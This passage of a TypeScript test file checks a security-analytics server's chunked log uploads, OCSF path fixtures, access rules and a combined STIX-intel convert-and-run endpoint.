    const rows = t.db.prepare("SELECT tenant_id, n, bytes, sha256, received_at FROM onboarding_chunk WHERE import_id=? ORDER BY n").all(id) as { tenant_id: string; n: number; bytes: number; sha256: string; received_at: string }[];
    expect(rows).toHaveLength(chunks);
    expect(rows[0]).toMatchObject({ tenant_id: "default", n: 0, bytes: 300, sha256: sha(bytes.subarray(0, 300)) });
    expect(rows.reduce((a, r) => a + r.bytes, 0)).toBe(bytes.length);
    expect(Date.parse(rows[0]!.received_at)).not.toBeNaN();
  });

  it("imports an EVTX file sent as raw chunks", async () => {
    if (!uvOk) return;
    const t = await mk();
    const bytes = fs.readFileSync(EVTX);
    const { res } = await uploadRaw(t, t.asPerson("ann", "analyst"), "raw-evtx", "Sysmon.evtx", "evtx", bytes, 30_000);
    expect(res.statusCode, res.body).toBe(201);
    expect(res.json()).toMatchObject({ status: "committed", sha256: sha(bytes), counts: { mapped: 4, not_process_creation: 45 } });
    expect(t.ledgerKinds(["onboarding.chunk_received"])).toHaveLength(0);
  }, 120_000);

  it("the failed and abandoned end entries carry the totals too", async () => {
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const b = (await call(t, "POST", "/v1/onboarding/imports", h, { source: "short-src", filename: "a.jsonl", kind: "jsonl", size: 100 })).json();
    expect((await rawPut(t, b.id, 0, h, Buffer.alloc(60, 65))).statusCode).toBe(200);
    expect((await call(t, "POST", `/v1/onboarding/imports/${b.id}/finish`, h)).statusCode).toBe(422);
    const failed = t.ledgerKinds(["onboarding.import_failed"]).find((e) => JSON.stringify(e).includes(b.id))!;
    expect(failed.data).toMatchObject({ reason: "size_mismatch", bytes: 60, chunks: 1, declared_size: 100, sha256: sha(Buffer.alloc(60, 65)) });
  });

  it("keeps the order rule, the declared-size cap and the chunk cap; an unwritten chunk leaves no row", async () => {
    env("MITHRIDATE_F_ONBOARDING_CHUNK_MAX_BYTES", "2048");
    const t = await mk();
    const h = t.asPerson("ann", "analyst");
    const b = (await call(t, "POST", "/v1/onboarding/imports", h, { source: "cap-raw", filename: "a.jsonl", kind: "jsonl", size: 5000 })).json();
    expect(b.chunk_bytes_max).toBe(2048);
    expect((await rawPut(t, b.id, 1, h, Buffer.from("x"))).statusCode).toBe(409);
    const tooBig = await rawPut(t, b.id, 0, h, Buffer.alloc(2049, 65));
    expect(tooBig.statusCode).toBe(413);
    expect(tooBig.json().error.code).toBe("too_large");
    expect((await rawPut(t, b.id, 0, h, Buffer.alloc(0))).statusCode).toBe(400);
    expect((await rawPut(t, b.id, 0, h, Buffer.alloc(2048, 65))).statusCode).toBe(200);
    expect((await rawPut(t, b.id, 1, h, Buffer.alloc(2048, 65))).statusCode).toBe(200);
    const past = await rawPut(t, b.id, 2, h, Buffer.alloc(1000, 65));
    expect(past.statusCode).toBe(413);
    expect(past.json().error.message).toMatch(/past the 5000 declared/);
    const rows = t.db.prepare("SELECT n FROM onboarding_chunk WHERE import_id=? ORDER BY n").all(b.id) as { n: number }[];
    expect(rows.map((r) => r.n)).toEqual([0, 1]);
    expect(t.db.prepare("SELECT received_bytes, next_chunk FROM onboarding_import WHERE id=?").get(b.id)).toEqual({ received_bytes: 4096, next_chunk: 2 });
    // Another analyst cannot add raw chunks to ann's upload.
    expect((await rawPut(t, b.id, 2, t.asPerson("zed", "analyst"), Buffer.from("x"))).statusCode).toBe(403);
    // The base64 form still holds its own, smaller cap (refused by size, as before).
    const big = await call(t, "PUT", `/v1/onboarding/imports/${b.id}/chunks/2`, h, { data: Buffer.alloc(900_000, 65).toString("base64") });
    expect(big.statusCode).toBe(413);
  });

  it("does not take octet-stream on any other onboarding route", async () => {
    const t = await mk();
    const r = await t.app.inject({ method: "POST", url: "/v1/onboarding/imports", headers: { ...t.asPerson("ann", "analyst"), "content-type": "application/octet-stream" }, payload: Buffer.from("abc") });
    expect(r.statusCode).toBe(415);
  });

  it("a ledger made by an earlier version, with one entry per chunk, still verifies and is still listed", async () => {
    const t = await mk();
    const ann = t.asPerson("ann", "analyst");
    t.svc.ledger!.append("ann", "onboarding.import_started", "imp_000000000001", { source: "old", kind: "jsonl", size: 9, tenant: "default" });
    t.svc.ledger!.append("ann", "onboarding.import_started", "imp_000000000001", { phase: "parsing", sha256: "0".repeat(64), tenant: "default" });
    t.svc.ledger!.append("ann", "onboarding.chunk_received", "imp_000000000001", { n: 0, bytes: 5, received: 5, tenant: "default" });
    t.svc.ledger!.append("ann", "onboarding.chunk_received", "imp_000000000001", { n: 1, bytes: 4, received: 9, tenant: "default" });
    // New work is chained after the old entries.
    await uploadRaw(t, ann, "after-old", "n.jsonl", "jsonl", Buffer.from(line(sysmon(1)) + "\n"));
    const v = (await call(t, "GET", "/v1/ledger/verify", t.h("viewer"))).json();
    expect(v.ok).toBe(true);
    expect(t.ledgerKinds(["onboarding.chunk_received"])).toHaveLength(2);
    expect(t.ledgerKinds(["onboarding.import_started"]).filter((e) => JSON.stringify(e).includes("imp_000000000001"))).toHaveLength(2);
    const listed = (await call(t, "GET", "/v1/ledger?kind=onboarding.chunk_received", t.h("viewer")));
    expect(listed.statusCode, listed.body).toBe(200);
    expect(JSON.stringify(listed.json())).toContain("imp_000000000001");
  });
});

describe("OCSF paths", () => {
  const fixture = JSON.parse(fs.readFileSync(path.join(ROOT, "server", "src", "features", "onboarding", "fixtures", "ocsf-1007-paths.json"), "utf8")) as {
    schema_version: string; checked_on: string; source_urls: string[]; paths: { path: string; exists: boolean }[]; checked_and_absent: { path: string; exists: boolean }[];
  };
  it("every non-null path in OCSF_TABLE is in the checked fixture as existing, and the fixture names its schema version, date and sources", () => {
    expect(fixture.schema_version).toMatch(/^\d+\.\d+\.\d+$/);
    expect(OCSF_CHECKED).toEqual({ schema_version: fixture.schema_version, checked_on: fixture.checked_on });
    expect(fixture.checked_on).toMatch(/^\d{4}-\d{2}-\d{2}$/);
    expect(fixture.source_urls.length).toBeGreaterThan(0);
    expect(fixture.source_urls.every((u) => u.startsWith("https://schema.ocsf.io/") || u.startsWith("https://github.com/ocsf/"))).toBe(true);
    const ok = new Set(fixture.paths.filter((p) => p.exists).map((p) => p.path));
    const used = OCSF_TABLE.filter((r) => r.ocsf !== null).map((r) => r.ocsf as string);
    expect(used.length).toBeGreaterThan(10);
    for (const p of used) expect(ok.has(p), `${p} is not in the fixture as existing`).toBe(true);
    // The fixture lists only what the table uses, and nothing it records as absent is used.
    expect([...ok].sort()).toEqual([...new Set(used)].sort());
    for (const a of fixture.checked_and_absent) { expect(a.exists).toBe(false); expect(used).not.toContain(a.path); }
  });
});


// ---- convert and run in one call ----
const engineOk = fs.existsSync(defaultEngineEntry());
describe.skipIf(!engineOk)("convert and run in one call", () => {
  const runsDir = () => path.join(os.tmpdir(), `mithridate-intel-runs-${process.pid}`);
  const fresh = () => fs.rmSync(runsDir(), { recursive: true, force: true });
  afterEach(fresh);
  const mk2 = async () => { fresh(); const t = await makeFeatureApp(["onboarding", "intelimport"], {}, { engineEntry: defaultEngineEntry() }); open.push(t); return t; };
  const ONE = (t: T, who: H, content: string, source = "vendor-feed") => call(t, "POST", "/v1/onboarding/intel/run", who, { source, content });
  const state = async (t: T, id: string) => (await call(t, "GET", `/v1/onboarding/intel/${id}/run`, t.asPerson("vi", "viewer"))).json();
  const settle = async (t: T, id: string) => { for (let i = 0; i < 240; i++) { const s = await state(t, id); if (s.state !== "running") return s; await new Promise((r) => setTimeout(r, 500)); } throw new Error("the run did not end in 120 s"); };
  /** Records of one conversion and run, without what differs by moment or request. */
  const records = (t: T, id: string) => ({
    ledger: t.ledgerKinds(["onboarding.intel_converted", "intelimport.run"]).map((e) => ({ kind: e.kind, target: e.data["target"], detail: Object.fromEntries(Object.entries(e.data).filter(([k]) => !["request_id", "ts", "seq", "time"].includes(k))) })),
    intel: Object.fromEntries(Object.entries(t.db.prepare("SELECT * FROM onboarding_intel WHERE id=?").get(id) as Record<string, unknown>).filter(([k]) => !k.startsWith("run_") && k !== "created_at")),
  });

  it("creates the same records as convert then POST /v1/intel/run, returns 202 with the run id, and the run stays a job to poll", async () => {
    const content = JSON.stringify(STIX);
    const two = await mk2();
    const ann2 = two.asPerson("ann", "analyst");
    const c = (await call(two, "POST", "/v1/onboarding/intel", ann2, { source: "vendor-feed", content })).json();
    const r2 = await two.app.inject({ method: "POST", url: "/v1/intel/run", headers: { ...ann2, "content-type": "application/json" }, payload: JSON.stringify(c.run_request) });
    expect(r2.statusCode, r2.body).toBe(201);
    const twoRecords = records(two, c.id);
    const twoRun = (await two.app.inject({ method: "GET", url: `/v1/intel/runs/${c.id}`, headers: two.h("viewer") })).json();
    await two.app.close(); open.pop();

    const one = await mk2();
    const ann = one.asPerson("ann", "analyst");
    const t0 = Date.now();
    const r = await ONE(one, ann, content);
    expect(r.statusCode, r.body).toBe(202);
    expect(Date.now() - t0).toBeLessThan(3000); // the answer does not wait for the run
    const b = r.json();
    expect(b).toMatchObject({ id: c.id, run_id: c.id, status: "running" });
    expect(b.converted.run_request.id).toBe(c.id);
    expect(b.converted.observables).toEqual(c.observables);
    expect((await state(one, c.id)).state).toBe("running");
    const done = await settle(one, c.id);
    expect(done).toMatchObject({ state: "done", error: null, run_id: c.id });
    expect(done.result.tdos).toBeGreaterThan(0);
    // The same records as the two-call path: the two ledger entries and the stored input, and the same run on disk.
    const oneRecords = records(one, c.id);
    expect(oneRecords).toEqual(twoRecords);
    expect(oneRecords.ledger.map((e) => e.kind)).toEqual(["onboarding.intel_converted", "intelimport.run"]);
    const oneRun = (await one.app.inject({ method: "GET", url: `/v1/intel/runs/${c.id}`, headers: one.h("viewer") })).json();
    const { generated_at: _a, ...oneRest } = oneRun, { generated_at: _b, ...twoRest } = twoRun; // the only field that differs is the time
    expect(oneRest).toEqual(twoRest);
    expect(done.result.id).toBe(c.id);
  }, 240_000);

  it("passes a refusal from the run through with its code and stores nothing: an id that already ran, and a second run by the same person while one is running", async () => {
    const t = await mk2();
    const ann = t.asPerson("ann", "analyst");
    const content = JSON.stringify(STIX);
    const first = await ONE(t, ann, content);
    expect(first.statusCode, first.body).toBe(202);
    const id = first.json().id as string;
    // One job at a time per person: a second input is refused as busy, at once, with the run's own words.
    const other = JSON.stringify(STIX) + " ";
    const busy = await ONE(t, ann, other);
    expect(busy.statusCode, busy.body).toBe(429);
    expect(busy.json().error.code).toBe("busy");
    expect(busy.headers["retry-after"]).toBe("30");
    expect(t.db.prepare("SELECT COUNT(*) c FROM onboarding_intel").get()).toEqual({ c: 1 });
    expect((await settle(t, id)).state).toBe("done");
    // The same input again: the run exists.
    const again = await ONE(t, ann, content);
    expect(again.statusCode, again.body).toBe(409);
    expect(again.json().error.code).toBe("run_exists");
    expect(t.ledgerKinds(["onboarding.intel_converted"])).toHaveLength(1);
    expect(t.ledgerKinds(["intelimport.run"])).toHaveLength(1);
    // A conversion refusal is the conversion's own.
    const bad = await ONE(t, ann, "{\"type\":\"bundle\",\"objects\":[]}");
    expect(bad.statusCode).toBe(422);
    expect(bad.json().error.code).toBe("not_usable");
  }, 240_000);

  it("needs the role POST /v1/intel/run needs: a viewer is refused by the route and by the API itself, and nothing is stored", async () => {
    const t = await mk2();
    const r = await ONE(t, t.asPerson("vi", "viewer"), JSON.stringify(STIX));
    expect(r.statusCode).toBe(403);
    expect(t.db.prepare("SELECT COUNT(*) c FROM onboarding_intel").get()).toEqual({ c: 0 });
    expect(t.ledgerKinds(["onboarding.intel_converted", "intelimport.run"])).toHaveLength(0);
    // The typed API checks the role itself, whoever calls it.
    const api = (t.features as unknown as { entries: Map<string, { api: { run(p: unknown, b: unknown): unknown } }> }).entries.get("intelimport")!.api;
    expect(() => api.run({ role: "viewer", ref: "k_x", person: "vi", kind: "key", tenant: "default" }, { text: "x".repeat(300), url: "https://example.org/a", id: "api-viewer" })).toThrowError(/needs analyst/);
    expect(() => api.run({ role: "sensor", ref: "k_y", person: null, kind: "key", tenant: "default" }, { text: "x".repeat(300), url: "https://example.org/a", id: "api-sensor" })).toThrowError(/needs analyst/);
    // The same body checks as the route.
    expect(() => api.run({ role: "analyst", ref: "k_z", person: "ann", kind: "key", tenant: "default" }, { text: "short", url: "https://example.org/a", id: "api-short" })).toThrowError(/fewer than 200/);
    expect(fs.existsSync(path.join(runsDir(), "api-short"))).toBe(false);
  });

  it("says plainly when the intel run feature is not active, and still converts", async () => {
    const t = await mk();
    const ann = t.asPerson("ann", "analyst");
    const r = await ONE(t, ann, JSON.stringify(STIX));
    expect(r.statusCode).toBe(503);
    expect(r.json().error.code).toBe("intel_run_unavailable");
    expect(t.ledgerKinds(["onboarding.intel_converted"])).toHaveLength(0);
    expect((await call(t, "POST", "/v1/onboarding/intel", ann, { source: "vendor-feed", content: JSON.stringify(STIX) })).statusCode).toBe(201);
  });
});
